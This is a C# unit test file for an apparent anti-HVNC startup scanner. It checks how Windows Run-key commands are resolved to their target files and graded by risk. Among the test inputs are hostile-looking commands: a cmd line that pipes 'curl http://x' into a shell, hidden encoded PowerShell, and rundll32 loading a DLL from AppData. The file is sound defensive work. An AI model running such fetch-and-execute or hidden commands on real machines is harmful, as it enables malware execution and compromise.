using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using Xunit;

namespace AntiHvnc.Tests
{
    public class StartupTargetTests
    {
        private const string Sys = @"C:\Windows\System32";

        private static Func<string, bool> Exists(params string[] files)
        {
            var set = new HashSet<string>(files, StringComparer.OrdinalIgnoreCase);
            return set.Contains;
        }

        [Fact]
        public void QuotedPathWithArguments()
        {
            var t = StartupScan.ResolveTarget(@"""C:\Program Files\App\app.exe"" --minimized", Exists(), Sys);
            Assert.Equal(@"C:\Program Files\App\app.exe", t.Path);
            Assert.Null(t.Host);
        }

        [Fact]
        public void UnquotedPathWithSpacesIsFoundOnDisk()
        {
            var t = StartupScan.ResolveTarget(@"C:\Program Files\My App\app.exe -x", Exists(@"C:\Program Files\My App\app.exe"), Sys);
            Assert.Equal(@"C:\Program Files\My App\app.exe", t.Path);
        }

        [Fact]
        public void UnquotedPathOfADeletedFileIsCutAfterExe()
        {
            var t = StartupScan.ResolveTarget(@"C:\Riot Games\Riot Client\RiotClientServices.exe --launch-background-mode", Exists(), Sys);
            Assert.Equal(@"C:\Riot Games\Riot Client\RiotClientServices.exe", t.Path);
        }

        [Fact]
        public void Rundll32PointsToTheDll()
        {
            var dll = @"C:\Users\x\AppData\Roaming\upd\core.dll";
            var t = StartupScan.ResolveTarget(@"rundll32.exe """ + dll + @""",Start", Exists(Sys + @"\rundll32.exe", dll), Sys);
            Assert.Equal(dll, t.Path);
            Assert.Equal("rundll32.exe", t.Host);
            Assert.False(t.Inline);
        }

        [Fact]
        public void PowerShellScriptFileIsTheTarget()
        {
            var ps1 = @"C:\Users\x\AppData\Local\Temp\a.ps1";
            var t = StartupScan.ResolveTarget(@"powershell.exe -WindowStyle Hidden -File " + ps1, Exists(Sys + @"\powershell.exe", ps1), Sys);
            Assert.Equal(ps1, t.Path);
        }

        [Fact]
        public void PowerShellWithInlineCodeIsMarked()
        {
            var t = StartupScan.ResolveTarget("powershell -w hidden -EncodedCommand SQBFAFgA", Exists(Sys + @"\powershell.exe"), Sys);
            Assert.True(t.Inline);
            Assert.Equal(Sys + @"\powershell.exe", t.Path);
        }

        [Fact]
        public void CmdWithInlineCommandIsMarked()
        {
            var t = StartupScan.ResolveTarget("cmd.exe /c start /min curl http://x | sh", Exists(Sys + @"\cmd.exe"), Sys);
            Assert.True(t.Inline);
        }

        [Fact]
        public void CmdRunningABatchFileIsNotInline()
        {
            var bat = @"C:\Tools\start.bat";
            var t = StartupScan.ResolveTarget(@"cmd.exe /c """ + bat + @"""", Exists(Sys + @"\cmd.exe", bat), Sys);
            Assert.False(t.Inline);
            Assert.Equal(bat, t.Path);
        }

        [Fact]
        public void PlainProgramIsNotAHost()
        {
            var t = StartupScan.ResolveTarget(@"""C:\Program Files\App\updater.exe"" /silent", Exists(@"C:\Program Files\App\updater.exe"), Sys);
            Assert.Null(t.Host);
            Assert.False(t.Inline);
        }

        [Fact]
        public void EnvironmentVariablesAreExpanded()
        {
            string win = Environment.GetEnvironmentVariable("windir");
            var t = StartupScan.ResolveTarget(@"%windir%\system32\SecurityHealthSystray.exe", Exists(win + @"\system32\SecurityHealthSystray.exe"), Sys);
            Assert.Equal(win + @"\system32\SecurityHealthSystray.exe", t.Path);
        }

        [Fact]
        public void EmptyCommandGivesNothing() => Assert.Null(StartupScan.ResolveTarget("  ", Exists(), Sys));
    }

    public class StartupItemTests
    {
        private static Item Item(string command)
        {
            var dir = TestDirs.New();
            try { return new Engine(dir).StartupItem(new StartupEntry { Location = "Run key (this user)", Name = "Test", Command = command }); }
            finally { TestDirs.Delete(dir); }
        }

        [Fact]
        public void MissingFileIsGrayNotRed()
        {
            var i = Item(@"""C:\Nope\gone-" + Guid.NewGuid().ToString("N") + @".exe""");
            Assert.Equal("Gray", i.Level);
            Assert.Equal("Startup", i.Category);
            Assert.Contains("does not exist", i.Reasons);
        }

        [Fact]
        public void SignedWindowsProgramIsGreen()
        {
            string exe = Path.Combine(Environment.GetEnvironmentVariable("windir"), "System32", "cmd.exe");
            var i = Item(@"""" + exe + @"""");
            Assert.Equal("Green", i.Level);
            Assert.Equal("Run key (this user)", i.Location);
        }

        [Fact]
        public void UnsignedProgramInAUserFolderIsOrange()
        {
            var dir = TestDirs.New();
            try
            {
                // a plain unsigned file with an .exe name: not a real program, so it cannot create desktops (stays Orange)
                string exe = Path.Combine(Path.GetTempPath(), "hvnc-startup-test-" + Guid.NewGuid().ToString("N") + ".exe");
                File.WriteAllText(exe, "not a program");
                try
                {
                    var i = new Engine(dir).StartupItem(new StartupEntry { Location = "Run key (this user)", Name = "Test", Command = "\"" + exe + "\"" });
                    Assert.Equal("Orange", i.Level);
                    Assert.Contains("not digitally signed", i.Reasons);
                    Assert.Contains("user-writable folder", i.Reasons);
                    Assert.DoesNotContain("SUSPICIOUS", i.Reasons);
                }
                finally { File.Delete(exe); }
            }
            finally { TestDirs.Delete(dir); }
        }

        [Fact]
        public void InlineScriptHostIsOrange()
        {
            var i = Item("powershell.exe -w hidden -EncodedCommand SQBFAFgA");
            Assert.Equal("Orange", i.Level);
            Assert.Contains("code written into the entry", i.Reasons);
        }

        [Fact]
        public void CollectingStartupEntriesDoesNotThrow()
        {
            var list = StartupScan.Collect();
            Assert.All(list, e => Assert.False(string.IsNullOrWhiteSpace(e.Command)));
        }
    }
}
